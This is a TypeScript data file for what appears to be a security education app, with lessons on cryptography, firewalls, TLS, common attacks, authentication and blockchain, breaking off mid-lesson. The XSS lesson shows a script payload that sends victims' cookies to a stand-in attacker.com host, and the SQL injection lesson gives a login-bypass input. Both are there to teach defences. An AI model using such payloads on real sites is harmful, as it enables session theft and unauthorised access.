export interface SubTopic {
  id: string;
  title: string;
  description: string;
  content: string;
  codeExample?: string;
  keyPoints: string[];
}

export interface Topic {
  id: string;
  title: string;
  description: string;
  icon: string;
  subtopics: SubTopic[];
}

export const topics: Topic[] = [
  {
    id: "cryptography",
    title: "Cryptography",
    description: "The art and science of securing communication through mathematical techniques.",
    icon: "Lock",
    subtopics: [
      {
        id: "crypto-basics",
        title: "Cryptography Basics",
        description: "Fundamental concepts of encryption and decryption.",
        content: `Cryptography is the practice of securing communication and data in the presence of adversaries. It transforms readable data (plaintext) into an unreadable format (ciphertext) to prevent unauthorized access.

**Core Concepts:**
- **Plaintext**: Original readable message
- **Ciphertext**: Encrypted, unreadable message
- **Encryption**: Process of converting plaintext to ciphertext
- **Decryption**: Process of converting ciphertext back to plaintext
- **Key**: Secret value used in encryption/decryption algorithms

**Goals of Cryptography (CIA + more):**
- **Confidentiality**: Only authorized parties can read the data
- **Integrity**: Data cannot be altered without detection
- **Authentication**: Verifying the identity of communicating parties
- **Non-repudiation**: Sender cannot deny having sent a message

Modern cryptography relies on computational hardness assumptions rather than obscurity.`,
        keyPoints: [
          "Cryptography protects data confidentiality and integrity",
          "Uses mathematical algorithms and keys for transformation",
          "Modern cryptography is open and peer-reviewed",
          "Strong encryption relies on computational hardness, not secrecy"
        ]
      },
      {
        id: "rsa",
        title: "RSA Algorithm",
        description: "Asymmetric encryption algorithm using public and private key pairs.",
        content: `RSA (Rivest–Shamir–Adleman) is one of the most widely used public-key cryptosystems. It enables secure data transmission over insecure channels.

**How RSA Works:**
1. **Key Generation**: Choose two large prime numbers p and q. Compute n = p × q and φ(n) = (p-1)(q-1). Choose public exponent e such that gcd(e, φ(n)) = 1. Compute private key d where e × d ≡ 1 mod φ(n).

2. **Encryption**: Ciphertext = M^e mod n (using public key)
3. **Decryption**: Plaintext = C^d mod n (using private key)

**Security Foundation**: The security of RSA relies on the computational difficulty of factoring large composite numbers (the integer factorization problem).

**Key Sizes**: Modern RSA uses 2048-bit or 4096-bit keys for security.`,
        codeExample: `# Python RSA Key Generation (simplified)
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

# Generate private key
private_key = rsa.generate_private_key(
    public_exponent=65537,
    key_size=2048,
)

# Extract public key
public_key = private_key.public_key()

# Encrypt with public key
encrypted = public_key.encrypt(
    b"Secret message",
    padding.OAEP(mgf=padding.MGF1(algorithm=hashes.SHA256()),
                 algorithm=hashes.SHA256(),
                 label=None)
)`,
        keyPoints: [
          "RSA uses a public key for encryption and private key for decryption",
          "Security is based on the difficulty of factoring large prime products",
          "RSA is slow for large data; typically used to encrypt symmetric keys",
          "Key sizes of 2048+ bits are recommended for production use"
        ]
      },
      {
        id: "diffie-hellman",
        title: "Diffie-Hellman Key Exchange",
        description: "Protocol for securely exchanging cryptographic keys over public channels.",
        content: `The Diffie-Hellman (DH) key exchange is a method for two parties to agree on a shared secret key over an insecure communication channel, without having previously shared any secret information.

**How it Works:**
1. Both parties agree on a large prime number p and a base g (public)
2. Alice chooses a secret number a and computes A = g^a mod p, sends A to Bob
3. Bob chooses a secret number b and computes B = g^b mod p, sends B to Alice
4. Alice computes the shared secret: s = B^a mod p = (g^b)^a mod p = g^(ab) mod p
5. Bob computes the shared secret: s = A^b mod p = (g^a)^b mod p = g^(ab) mod p

**Key Insight**: Both arrive at the same shared secret without ever transmitting it directly.

**Security**: Relies on the discrete logarithm problem being computationally hard.

**Modern Use**: TLS/SSL uses Elliptic Curve Diffie-Hellman (ECDH) for key exchange.`,
        keyPoints: [
          "Allows two parties to agree on a shared secret over public channels",
          "No shared secret needs to be transmitted",
          "Security depends on the difficulty of the discrete logarithm problem",
          "Widely used in TLS/SSL for secure web connections"
        ]
      },
      {
        id: "sha",
        title: "SHA (Secure Hash Algorithm)",
        description: "Family of cryptographic hash functions for data integrity verification.",
        content: `SHA (Secure Hash Algorithm) is a family of cryptographic hash functions that take an input and produce a fixed-size string of bytes (hash/digest). The output is deterministic — the same input always produces the same hash.

**SHA Family:**
- **SHA-1**: 160-bit output, now considered insecure (collision attacks found)
- **SHA-256**: 256-bit output, part of SHA-2 family, widely used in Bitcoin
- **SHA-512**: 512-bit output, part of SHA-2 family, used for high-security applications
- **SHA-3**: Latest NIST standard, based on Keccak, different internal design

**Properties of a Good Hash Function:**
- **Deterministic**: Same input → same output
- **Fast computation**: Should quickly compute hash for any input
- **Preimage resistance**: Hard to reverse-engineer input from hash
- **Second preimage resistance**: Hard to find different input with same hash
- **Collision resistance**: Hard to find two different inputs with same hash

**Common Uses**: Password storage (with salt), data integrity checks, digital signatures, blockchain.`,
        codeExample: `# Python SHA-256 Example
import hashlib

# Hash a string
message = b"Hello, World!"
hash_object = hashlib.sha256(message)
hex_digest = hash_object.hexdigest()
print(f"SHA-256: {hex_digest}")
# Output: dffd6021bb2bd5b0af676290809ec3a53191dd81c7f70a4b28688a362182986f

# Hash a file
with open("file.txt", "rb") as f:
    file_hash = hashlib.sha256(f.read()).hexdigest()`,
        keyPoints: [
          "SHA produces a fixed-size output regardless of input size",
          "SHA-256 is the current standard for most applications",
          "SHA-1 is deprecated due to collision vulnerabilities",
          "Hashing is one-way: you cannot recover the original input from the hash"
        ]
      },
      {
        id: "hmac-cmac",
        title: "HMAC and CMAC",
        description: "Message authentication codes for verifying data integrity and authenticity.",
        content: `HMAC (Hash-based Message Authentication Code) and CMAC (Cipher-based Message Authentication Code) are mechanisms for verifying both the integrity and authenticity of a message.

**HMAC (Hash-based MAC):**
- Uses a cryptographic hash function (like SHA-256) combined with a secret key
- HMAC(K, m) = Hash((K' ⊕ opad) || Hash((K' ⊕ ipad) || m))
- Provides both data integrity and authentication
- Resistant to length extension attacks

**CMAC (Cipher-based MAC):**
- Uses a block cipher (like AES) instead of a hash function
- Computes a MAC by encrypting the message using a block cipher
- More efficient in environments where hardware AES acceleration is available

**When to use:**
- Use HMAC when you need a keyed hash (most common)
- Use CMAC when AES hardware acceleration is available
- Both ensure message hasn't been tampered with and came from someone with the key`,
        keyPoints: [
          "HMAC uses a hash function; CMAC uses a block cipher",
          "Both provide message integrity and authentication",
          "Requires a shared secret key between sender and receiver",
          "HMAC-SHA256 is the most common choice in practice"
        ]
      },
      {
        id: "symmetric-vs-asymmetric",
        title: "Symmetric vs Asymmetric Encryption",
        description: "Comparison of two fundamental encryption approaches.",
        content: `Understanding the difference between symmetric and asymmetric encryption is crucial for building secure systems.

**Symmetric Encryption:**
- Uses a single shared key for both encryption and decryption
- Fast and efficient for large amounts of data
- Examples: AES, DES, 3DES, ChaCha20
- Challenge: Securely sharing the key between parties
- Best for: Encrypting bulk data, file encryption, disk encryption

**Asymmetric Encryption:**
- Uses a key pair: public key (encrypt) and private key (decrypt)
- Much slower than symmetric encryption
- Examples: RSA, ECC, ElGamal
- Best for: Key exchange, digital signatures, certificate management
- Anyone can encrypt with public key; only private key holder can decrypt

**Hybrid Approach (Best Practice):**
Most secure systems use a hybrid approach: asymmetric encryption to exchange a symmetric key, then symmetric encryption for the actual data transfer. This is exactly how TLS works.`,
        keyPoints: [
          "Symmetric: one key for both operations, fast but key distribution is hard",
          "Asymmetric: key pair, slower but solves key distribution",
          "Modern systems use hybrid: asymmetric for key exchange, symmetric for data",
          "AES-256 is the current gold standard for symmetric encryption"
        ]
      }
    ]
  },
  {
    id: "network-security",
    title: "Network Security",
    description: "Techniques and protocols for securing data during network transmission.",
    icon: "Network",
    subtopics: [
      {
        id: "osi-security",
        title: "OSI Security Architecture",
        description: "Security mechanisms organized across the OSI model layers.",
        content: `The OSI Security Architecture (ISO 7498-2) defines security services and mechanisms that can be applied at different layers of the OSI model.

**Security Services:**
- **Authentication**: Verifying identity of communicating parties
- **Access Control**: Restricting access to authorized users
- **Data Confidentiality**: Protecting data from unauthorized disclosure
- **Data Integrity**: Ensuring data hasn't been modified
- **Non-repudiation**: Preventing denial of communication

**Security Mechanisms by Layer:**
- **Layer 2 (Data Link)**: PPTP, L2TP, MACsec
- **Layer 3 (Network)**: IPsec, packet filtering
- **Layer 4 (Transport)**: SSL/TLS, TCP wrappers
- **Layer 7 (Application)**: HTTPS, S/MIME, application firewalls

**Defense in Depth**: Security should be implemented at multiple layers for robust protection.`,
        keyPoints: [
          "Security services can be implemented at any OSI layer",
          "IPsec operates at Layer 3, TLS at Layer 4",
          "Defense in Depth means multiple layers of security",
          "Authentication can happen at every layer"
        ]
      },
      {
        id: "firewalls",
        title: "Firewalls",
        description: "Network security devices that monitor and control incoming and outgoing traffic.",
        content: `A firewall is a network security system that monitors and controls incoming and outgoing network traffic based on predetermined security rules. It acts as a barrier between a trusted internal network and untrusted external networks.

**Types of Firewalls:**
- **Packet Filtering**: Examines packets and allows/drops based on source/destination IP, port, protocol
- **Stateful Inspection**: Tracks the state of active connections and makes decisions based on connection context
- **Application Layer (Proxy)**: Inspects actual application-layer data, can understand HTTP, FTP, etc.
- **Next-Generation (NGFW)**: Includes deep packet inspection, intrusion prevention, application awareness

**Firewall Rules Example:**
- ALLOW TCP from 192.168.1.0/24 to ANY port 80
- DENY TCP from ANY to ANY port 23 (Telnet)
- ALLOW TCP from ANY to 10.0.0.5 port 443
- DENY ALL (implicit deny rule)

**Best Practices:**
- Default deny all, explicitly allow needed traffic
- Use the principle of least privilege
- Regularly review and update firewall rules
- Log and monitor all traffic`,
        keyPoints: [
          "Firewalls control traffic based on security rules",
          "Stateful firewalls are more secure than simple packet filters",
          "NGFWs provide deep packet inspection and application awareness",
          "Always follow the default-deny security principle"
        ]
      },
      {
        id: "vpns",
        title: "VPNs",
        description: "Virtual Private Networks create secure tunnels over public networks.",
        content: `A Virtual Private Network (VPN) extends a private network across a public network, enabling users to send and receive data as if their devices were directly connected to the private network.

**How VPNs Work:**
1. Establish a tunnel through the public internet
2. Encrypt all traffic passing through the tunnel
3. Authenticate both endpoints
4. Route traffic through the VPN server

**VPN Protocols:**
- **OpenVPN**: Open-source, highly configurable, uses SSL/TLS
- **WireGuard**: Modern, lightweight, fast, uses ChaCha20
- **IPsec**: Standard for site-to-site VPNs, operates at Layer 3
- **IKEv2**: Fast reconnection, good for mobile devices

**VPN Types:**
- **Remote Access VPN**: Individual users connect to corporate network
- **Site-to-Site VPN**: Connects entire networks (e.g., branch offices)
- **SSL VPN**: Browser-based access, no client needed

**Security Considerations:**
- Always use strong encryption (AES-256)
- Verify VPN server identity with certificates
- Be aware of VPN logging policies
- Kill switches prevent traffic leaks if VPN drops`,
        keyPoints: [
          "VPNs encrypt traffic over public networks",
          "WireGuard is the modern, preferred protocol for speed and security",
          "IPsec is standard for enterprise site-to-site connections",
          "Always use strong encryption and certificate verification"
        ]
      },
      {
        id: "ssl-tls",
        title: "SSL/TLS",
        description: "Cryptographic protocols for securing communications over computer networks.",
        content: `TLS (Transport Layer Security) and its predecessor SSL (Secure Sockets Layer) are cryptographic protocols designed to provide secure communication over a network. TLS is the modern standard; SSL is deprecated.

**How TLS Works (TLS Handshake):**
1. **Client Hello**: Client sends supported TLS versions, cipher suites, and a random value
2. **Server Hello**: Server responds with chosen version, cipher suite, certificate, and random value
3. **Key Exchange**: Client verifies certificate, generates pre-master secret, encrypts with server's public key
4. **Session Keys**: Both derive symmetric session keys from the random values and pre-master secret
5. **Finished**: Both send encrypted "finished" messages to verify handshake success

**TLS 1.3 Improvements:**
- Faster handshake (1-RTT instead of 2-RTT)
- Removed legacy/weak cipher suites
- Forward secrecy by default (Ephemeral key exchange)
- Encrypted handshake extensions (except SNI)

**Certificate Validation:**
- Verify certificate chain to a trusted root CA
- Check certificate validity dates
- Verify hostname matches certificate
- Ensure certificate hasn't been revoked (CRL/OCSP)`,
        keyPoints: [
          "TLS 1.3 is the current standard; SSL is deprecated",
          "TLS uses asymmetric encryption for key exchange, symmetric for data",
          "Always verify server certificates and their chain of trust",
          "Forward secrecy prevents past sessions from being decrypted if keys are compromised"
        ]
      },
      {
        id: "ids",
        title: "Intrusion Detection Systems",
        description: "Systems that monitor networks or systems for malicious activity.",
        content: `An Intrusion Detection System (IDS) monitors network traffic or system activities for malicious behavior or policy violations. An Intrusion Prevention System (IPS) can additionally take action to block detected threats.

**Types of IDS:**
- **NIDS (Network-based)**: Monitors network traffic across the entire network
- **HIDS (Host-based)**: Monitors activities on a single host (log files, system calls, file changes)
- **Signature-based**: Detects known attack patterns from a database
- **Anomaly-based**: Detects deviations from normal behavior using baselines

**How IDS Works:**
1. **Capture**: Collect network packets or system events
2. **Analyze**: Compare against signatures or anomaly models
3. **Alert**: Generate alerts when suspicious activity is detected
4. **Log**: Record all findings for forensic analysis

**Popular IDS/IPS Tools:**
- **Snort**: Open-source NIDS/NIPS with extensive rule sets
- **Suricata**: High-performance IDS/IPS with multi-threading
- **OSSEC**: Open-source HIDS with log analysis and file integrity monitoring
- **Zeek (formerly Bro)**: Network analysis framework for deep traffic inspection

**IDS vs Firewall**: Firewalls prevent based on rules; IDS detects based on behavior. Both are needed.`,
        keyPoints: [
          "NIDS monitors network traffic; HIDS monitors individual hosts",
          "Signature-based detects known threats; anomaly-based detects unknown ones",
          "IPS can actively block threats; IDS only alerts",
          "IDS and firewalls complement each other for layered security"
        ]
      }
    ]
  },
  {
    id: "cyber-attacks",
    title: "Cyber Attacks",
    description: "Common attack vectors and techniques used by malicious actors.",
    icon: "ShieldAlert",
    subtopics: [
      {
        id: "sql-injection",
        title: "SQL Injection",
        description: "Attack technique that inserts malicious SQL code into database queries.",
        content: `SQL Injection (SQLi) is a code injection attack where malicious SQL statements are inserted into application queries through user input. This can allow attackers to view, modify, or delete database data.

**How it Works:**
When an application constructs SQL queries using unsanitized user input:

**Vulnerable Example:**
SELECT * FROM users WHERE username = 'user_input' AND password = 'password_input'

If an attacker inputs: 'admin' --' 
The query becomes: SELECT * FROM users WHERE username = 'admin' --' AND password = '...'
The double-dash comments out the rest of the query, bypassing authentication.

**Attack Types:**
- **Union-based**: Uses UNION to retrieve data from other tables
- **Error-based**: Forces database errors to reveal information
- **Blind SQLi**: No visible errors, attacker infers data through yes/no questions
- **Time-based**: Uses time delays to infer data (e.g., SLEEP(5))

**Prevention:**
- **Parameterized Queries (Prepared Statements)**: The most effective defense
- **Input Validation**: Whitelist allowed characters and patterns
- **ORMs**: Use Object-Relational Mappers that handle escaping automatically
- **Least Privilege**: Database user should have minimal required permissions
- **WAF**: Web Application Firewall can catch common SQLi patterns`,
        codeExample: `// VULNERABLE - Never do this
String query = "SELECT * FROM users WHERE username = '" + username + "'";

// SECURE - Use parameterized queries
String query = "SELECT * FROM users WHERE username = ?";
PreparedStatement stmt = connection.prepareStatement(query);
stmt.setString(1, username);
ResultSet rs = stmt.executeQuery();

// SECURE - Python with psycopg2
cursor.execute("SELECT * FROM users WHERE username = %s", (username,))`,
        keyPoints: [
          "SQLi occurs when user input is directly concatenated into SQL queries",
          "Parameterized queries are the most effective defense",
          "Input validation and least privilege are also important",
          "Never trust user input - always sanitize and validate"
        ]
      },
      {
        id: "phishing",
        title: "Phishing",
        description: "Social engineering attacks that trick users into revealing sensitive information.",
        content: `Phishing is a social engineering attack where attackers impersonate legitimate entities to trick victims into revealing sensitive information such as passwords, credit card numbers, or personal data.

**Common Phishing Types:**
- **Email Phishing**: Mass emails pretending to be from banks, services, or colleagues
- **Spear Phishing**: Targeted attacks on specific individuals or organizations
- **Whaling**: Phishing targeting high-level executives
- **Vishing**: Voice phishing over phone calls
- **Smishing**: SMS phishing via text messages
- **Clone Phishing**: Creating a nearly identical copy of a legitimate email

**Red Flags:**
- Urgent or threatening language
- Requests for sensitive information
- Mismatched URLs (hover to check)
- Spelling and grammar errors
- Unexpected attachments
- Generic greetings instead of using your name

**Prevention:**
- Verify sender identity before clicking links
- Check URLs carefully (https:// and correct domain)
- Enable MFA on all accounts
- Use email filters and spam detection
- Report phishing attempts to IT security teams
- Security awareness training for all employees`,
        keyPoints: [
          "Phishing exploits human trust rather than technical vulnerabilities",
          "Always verify sender identity and check URLs before clicking",
          "MFA significantly reduces the impact of stolen credentials",
          "Security awareness training is the best long-term defense"
        ]
      },
      {
        id: "spyware",
        title: "Spyware",
        description: "Malicious software that secretly gathers information about users.",
        content: `Spyware is a type of malware that secretly monitors and collects information about a user's activities, often without their knowledge or consent. It can capture keystrokes, browsing history, passwords, and more.

**Types of Spyware:**
- **Keyloggers**: Record every keystroke typed
- **Adware**: Collects browsing data to serve targeted ads
- **Trojans**: Disguised as legitimate software to steal data
- **Stalkerware**: Installed by someone close to the victim (often abusive partners)
- **System Monitors**: Track all computer activities

**Signs of Infection:**
- Sluggish system performance
- Unexpected browser toolbars or extensions
- Frequent pop-ups or ads
- Changed homepage or search engine
- Unknown programs running at startup
- Unusual network activity

**Prevention:**
- Keep operating system and software updated
- Use reputable antivirus/anti-malware software
- Be cautious when downloading software
- Read permissions before installing apps
- Avoid clicking suspicious links or attachments
- Regularly scan your system for malware
- Use a firewall to monitor network connections`,
        keyPoints: [
          "Spyware collects data without user consent or knowledge",
          "Keyloggers are particularly dangerous as they capture all typed input",
          "Keep systems updated and use security software",
          "Be cautious about what software you install and permissions you grant"
        ]
      },
      {
        id: "keyloggers",
        title: "Keyloggers",
        description: "Surveillance software that records keystrokes on a device.",
        content: `A keylogger is a form of spyware that records every keystroke typed on a keyboard. Keyloggers can be hardware-based (physical devices) or software-based (installed programs).

**Hardware Keyloggers:**
- Physical devices inserted between keyboard and computer
- USB keyloggers, PS/2 keyloggers, wireless signal interceptors
- Very difficult to detect with software
- Require physical access to install

**Software Keyloggers:**
- Kernel-based: Operating at the OS level, very difficult to detect
- API-based: Using Windows API hooks to intercept keystrokes
- Form-grabbing: Intercepting data before it reaches the browser
- Memory-injection: Injecting code into legitimate processes

**Detection:**
- Unusual system slowness during typing
- Strange processes in Task Manager
- Network traffic when not actively browsing
- Antivirus/anti-malware scans
- Behavioral analysis tools
- Monitor for unexpected outbound connections

**Prevention:**
- Use on-screen keyboards for sensitive inputs
- Enable MFA (keyloggers can't capture SMS/app tokens easily)
- Keep antivirus software updated
- Use application whitelisting
- Be cautious with public/shared computers
- Consider password managers with auto-fill (bypasses keyloggers)`,
        keyPoints: [
          "Keyloggers capture everything typed on a keyboard",
          "Hardware keyloggers require physical access but are undetectable by software",
          "Password managers with auto-fill can bypass software keyloggers",
          "MFA makes stolen passwords less useful to attackers"
        ]
      },
      {
        id: "xss",
        title: "Cross-Site Scripting (XSS)",
        description: "Attacks that inject malicious scripts into web pages viewed by other users.",
        content: `Cross-Site Scripting (XSS) is a web security vulnerability that allows attackers to inject malicious client-side scripts into web pages viewed by other users. This can steal cookies, session tokens, or perform actions on behalf of the victim.

**Types of XSS:**
- **Stored XSS**: Malicious script is permanently stored on the target server (e.g., in a database, comment, or forum post)
- **Reflected XSS**: Malicious script comes from the current HTTP request (e.g., in a URL parameter)
- **DOM-based XSS**: Vulnerability exists in client-side code, not server-side

**Attack Example:**
An attacker submits a comment containing: [script] document.location="https://attacker.com/steal?cookie="+document.cookie [/script]
When other users view the page, their cookies are sent to the attacker's server.

**Prevention:**
- **Output Encoding**: Escape special characters before displaying user input
- **Content Security Policy (CSP)**: Restrict sources of executable scripts
- **Input Validation**: Validate and sanitize all user input
- **HttpOnly Cookies**: Prevent JavaScript from accessing cookies
- **XSS Filters**: Modern browsers have built-in XSS filters (X-XSS-Protection header)
- **Framework Protections**: Use modern frameworks that auto-escape by default`,
        codeExample: `// VULNERABLE - Never directly insert user input into HTML
element.innerHTML = userInput;

// SECURE - Use textContent instead of innerHTML
element.textContent = userInput;

// SECURE - React auto-escapes by default
// {userInput} is safe in JSX

// SECURE - Output encoding with DOMPurify
import DOMPurify from 'dompurify';
const clean = DOMPurify.sanitize(dirtyHtml);

// CSP Header
Content-Security-Policy: default-src 'self'; script-src 'self';`,
        keyPoints: [
          "XSS injects malicious JavaScript into web pages",
          "Stored XSS is the most dangerous as it affects all users who view the content",
          "Always encode/escape user input before rendering in HTML",
          "Content Security Policy (CSP) is a powerful defense against XSS"
        ]
      },
      {
        id: "dos",
        title: "Denial of Service (DoS)",
        description: "Attacks that make systems or networks unavailable to legitimate users.",
        content: `A Denial of Service (DoS) attack aims to make a machine or network resource unavailable to its intended users by overwhelming it with traffic or requests. A Distributed Denial of Service (DDoS) uses multiple compromised systems.

**Types of DoS/DDoS Attacks:**
- **Volumetric Attacks**: Overwhelm bandwidth with massive traffic (UDP floods, ICMP floods)
- **Protocol Attacks**: Exploit protocol weaknesses (SYN floods, Ping of Death, Smurf)
- **Application Layer Attacks**: Target specific application vulnerabilities (HTTP floods, Slowloris)
- **Amplification**: Use reflection servers to multiply attack traffic (DNS amplification, NTP amplification)

**Attack Mechanisms:**
- **SYN Flood**: Send many SYN packets without completing the handshake, exhausting connection tables
- **UDP Flood**: Send massive UDP packets to random ports, causing host to check for non-existent applications
- **HTTP Flood**: Send many legitimate-looking HTTP requests, exhausting web server resources

**Mitigation:**
- **Rate Limiting**: Restrict requests per IP
- **DDoS Protection Services**: Cloudflare, AWS Shield, Akamai
- **Load Balancing**: Distribute traffic across multiple servers
- **Blackholing**: Route attack traffic to a null interface
- **Anycast Network**: Distribute traffic across geographically dispersed servers
- **WAF**: Web Application Firewall for application-layer attacks`,
        keyPoints: [
          "DoS aims to make services unavailable; DDoS uses multiple sources",
          "SYN floods exhaust connection tables; UDP floods consume bandwidth",
          "DDoS protection services like Cloudflare are essential for high-availability sites",
          "Layered defense: rate limiting, WAF, and CDN services together"
        ]
      }
    ]
  },
  {
    id: "authentication",
    title: "Authentication & Access Control",
    description: "Methods for verifying identity and controlling resource access.",
    icon: "Fingerprint",
    subtopics: [
      {
        id: "kerberos",
        title: "Kerberos",
        description: "Network authentication protocol using tickets and symmetric key cryptography.",
        content: `Kerberos is a network authentication protocol designed to provide strong authentication for client/server applications using secret-key cryptography. It was developed at MIT and is widely used in enterprise environments (especially Windows Active Directory).

**How Kerberos Works:**
1. **Authentication Service (AS)**: Client sends credentials to AS, receives Ticket Granting Ticket (TGT)
2. **Ticket Granting Service (TGS)**: Client uses TGT to request service tickets for specific resources
3. **Service Access**: Client presents service ticket to the target server to access resources

**Key Components:**
- **KDC (Key Distribution Center)**: Central server containing AS and TGS
- **Principal**: Any entity that can request a ticket (user, service, host)
- **TGT (Ticket Granting Ticket)**: Used to request service tickets
- **Service Ticket**: Grants access to a specific service
- **Session Key**: Shared secret between client and service

**Advantages:**
- Passwords never travel over the network
- Single sign-on (SSO) experience
- Mutual authentication (both parties verify each other)
- Time-limited tickets reduce replay attack risk

**Disadvantages:**
- KDC is a single point of failure
- Requires clock synchronization (tickets are time-limited)
- Complex setup and management`,
        keyPoints: [
          "Kerberos uses tickets instead of sending passwords over the network",
          "KDC is the central authority for authentication",
          "Provides single sign-on (SSO) and mutual authentication",
          "Widely used in enterprise Windows environments"
        ]
      },
      {
        id: "mfa",
        title: "Multi-Factor Authentication (MFA)",
        description: "Security system requiring multiple methods of authentication from independent categories.",
        content: `Multi-Factor Authentication (MFA) requires users to provide two or more verification factors to gain access to a resource. It adds an additional layer of security beyond just passwords.

**Authentication Factors:**
1. **Something You Know**: Password, PIN, security question
2. **Something You Have**: Phone, security token, smart card, hardware key (YubiKey)
3. **Something You Are**: Fingerprint, facial recognition, iris scan, voice
4. **Somewhere You Are**: Location-based (IP address, GPS)
5. **Something You Do**: Behavioral biometrics (typing pattern, mouse movements)

**MFA Methods:**
- **SMS/Email OTP**: One-time code sent via text or email
- **Authenticator Apps**: TOTP (Time-based OTP) using apps like Google Authenticator, Authy
- **Push Notifications**: Approve login via mobile app notification
- **Hardware Keys**: Physical USB keys (YubiKey, FIDO2/WebAuthn)
- **Biometric**: Fingerprint, face recognition, iris scan

**Best Practices:**
- Use hardware keys (FIDO2/WebAuthn) for highest security
- Avoid SMS-based 2FA when possible (SIM swapping attacks)
- Enable MFA on all critical accounts (email, banking, cloud services)
- Use authenticator apps or hardware keys as primary methods
- Have backup codes stored securely in case of device loss`,
        keyPoints: [
          "MFA requires at least two different authentication factors",
          "Hardware security keys (FIDO2) are the most secure MFA method",
          "SMS-based 2FA is vulnerable to SIM swapping attacks",
          "Enable MFA on all critical accounts immediately"
        ]
      },
      {
        id: "password-security",
        title: "Password Security",
        description: "Best practices for creating, storing, and managing secure passwords.",
        content: `Passwords remain the most common authentication method. Proper password security is critical for protecting accounts and data.

**Password Best Practices:**
- **Length over complexity**: A 16-character passphrase is better than a complex 8-character password
- **Use passphrases**: Multiple random words (e.g., "correct-horse-battery-staple")
- **Unique per account**: Never reuse passwords across different services
- **Avoid personal info**: Don't use birthdays, pet names, or dictionary words
- **Regular changes**: Change passwords after suspected breaches

**Password Storage (For Developers):**
- **Never store passwords in plaintext**
- **Always hash passwords** with a strong algorithm (bcrypt, Argon2, scrypt, PBKDF2)
- **Use salts**: Random data added to each password before hashing to prevent rainbow table attacks
- **Use pepper**: A server-side secret added to the hash (kept separate from the database)
- **Slow hash functions**: Use algorithms that are intentionally slow to compute

**Password Managers:**
- Generate and store strong, unique passwords for every account
- Examples: Bitwarden, 1Password, KeePass, Dashlane
- Use a strong master password and enable MFA
- Never store master password in the cloud without encryption

**Common Attacks:**
- **Brute Force**: Trying every possible combination
- **Dictionary Attack**: Trying common passwords and dictionary words
- **Rainbow Table**: Precomputed hashes for quick lookup
- **Credential Stuffing**: Using leaked username/password pairs on other sites`,
        codeExample: `# Python - Secure Password Hashing with bcrypt
import bcrypt

# Generate a salt and hash a password
password = b"user_password"
salt = bcrypt.gensalt(rounds=12)  # 12 rounds = ~0.3s per hash
hashed = bcrypt.hashpw(password, salt)

# Verify a password
if bcrypt.checkpw(password, hashed):
    print("Password matches!")
else:
    print("Password does not match!")

# JavaScript (Node.js) with bcrypt
const bcrypt = require('bcrypt');
const saltRounds = 12;
const hash = await bcrypt.hash(password, saltRounds);
const match = await bcrypt.compare(password, hash);`,
        keyPoints: [
          "Use long passphrases (16+ characters) rather than complex short passwords",
          "Never reuse passwords across different services",
          "Always use bcrypt, Argon2, or scrypt for password hashing",
          "Use a password manager to generate and store unique passwords"
        ]
      },
      {
        id: "digital-signatures",
        title: "Digital Signatures",
        description: "Cryptographic mechanism for verifying message authenticity and integrity.",
        content: `A digital signature is a cryptographic technique that verifies the authenticity, integrity, and non-repudiation of a digital message or document. It is the digital equivalent of a handwritten signature.

**How Digital Signatures Work:**
1. **Hash the Message**: Compute a hash of the original document
2. **Sign the Hash**: Encrypt the hash with the sender's private key
3. **Send**: Transmit both the original message and the signature
4. **Verify**: Recipient decrypts signature with sender's public key and compares hash

**Properties:**
- **Authenticity**: Proves the message was signed by the private key holder
- **Integrity**: Any modification to the message invalidates the signature
- **Non-repudiation**: Signer cannot deny having signed the message

**Digital Signature Algorithms:**
- **RSA Signatures**: Use RSA private key to sign, public key to verify
- **DSA (Digital Signature Algorithm)**: US federal standard
- **ECDSA (Elliptic Curve DSA)**: Based on elliptic curve cryptography, smaller keys
- **EdDSA (Edwards-curve DSA)**: Modern, fast, secure (Ed25519 is popular)

**Common Uses:**
- Software distribution (verifying downloaded files)
- Email security (S/MIME, PGP)
- Code signing (applets, drivers, applications)
- Document signing (PDFs, legal contracts)
- Blockchain transactions (cryptocurrency)`,
        keyPoints: [
          "Digital signatures provide authenticity, integrity, and non-repudiation",
          "The private key signs; the public key verifies",
          "ECDSA and EdDSA offer smaller keys with equivalent security to RSA",
          "Digital signatures are used in code signing, document signing, and blockchain"
        ]
      }
    ]
  },
  {
    id: "blockchain",
    title: "Blockchain Security",
    description: "Security concepts and vulnerabilities in blockchain technology.",
    icon: "Link",
    subtopics: [
      {
        id: "mining-pools",
        title: "Mining Pools",
        description: "Groups of miners combining computational resources to increase mining rewards.",
        content: `A mining pool is a group of cryptocurrency miners who combine their computational resources over a network to strengthen their probability of finding a block and earning the reward.

**How Mining Pools Work:**
1. Miners join a pool and contribute their hash power
2. The pool coordinator distributes work to miners
3. When a block is found, the reward is distributed among participants
4. Distribution is based on contributed work (shares submitted)

**Reward Distribution Methods:**
- **PPS (Pay Per Share)**: Fixed payout per share, pool bears risk
- **PPLNS (Pay Per Last N Shares)**: Rewards based on recent shares, higher variance
- **FPPS (Full Pay Per Share)**: PPS + transaction fees included
- **Solo Mining**: No pool, all or nothing reward

**Security Concerns:**
- **Pool Centralization**: Large pools control significant hash power
- **51% Risk**: If a pool exceeds 50% of network hash rate, it could attack the network
- **Pool Operator Trust**: Operators could theoretically withhold rewards
- **DDoS**: Pools are targets for DDoS attacks to disrupt mining

**Mitigation:**
- Decentralized mining pools (P2Pool)
- Stratum V2 protocol (improves decentralization)
- Hashrate caps to prevent any single pool from dominating`,
        keyPoints: [
          "Mining pools allow small miners to earn consistent rewards",
          "Pool centralization is a risk to network decentralization",
          "P2Pool and Stratum V2 aim to make pools more decentralized",
          "No single pool should exceed 50% of network hash rate"
        ]
      },
      {
        id: "51-percent",
        title: "51% Attack",
        description: "Attack where a single entity gains majority control of network hash rate.",
        content: `A 51% attack occurs when a single entity or group gains control of more than 50% of a blockchain network's mining hash rate or staking power. This majority control allows them to disrupt the network.

**Possible Attacks with 51% Control:**
- **Double Spending**: Reverse confirmed transactions to spend the same coins twice
- **Transaction Blocking**: Prevent specific transactions from being confirmed
- **Selfish Mining**: Mine privately and release blocks strategically to earn more rewards
- **Prevent Miner Rewards**: Block other miners from earning block rewards

**What Attackers CANNOT Do:**
- Create new coins out of thin air
- Steal coins from other wallets
- Change the maximum supply limit
- Completely destroy the network

**Real-World Incidents:**
- Bitcoin Gold (2018, 2020): Multiple attacks, millions lost
- Ethereum Classic (2019, 2020): Several 51% attacks
- Vertcoin (2018-2019): Multiple attacks
- Bitcoin itself has never been successfully 51% attacked

**Prevention:**
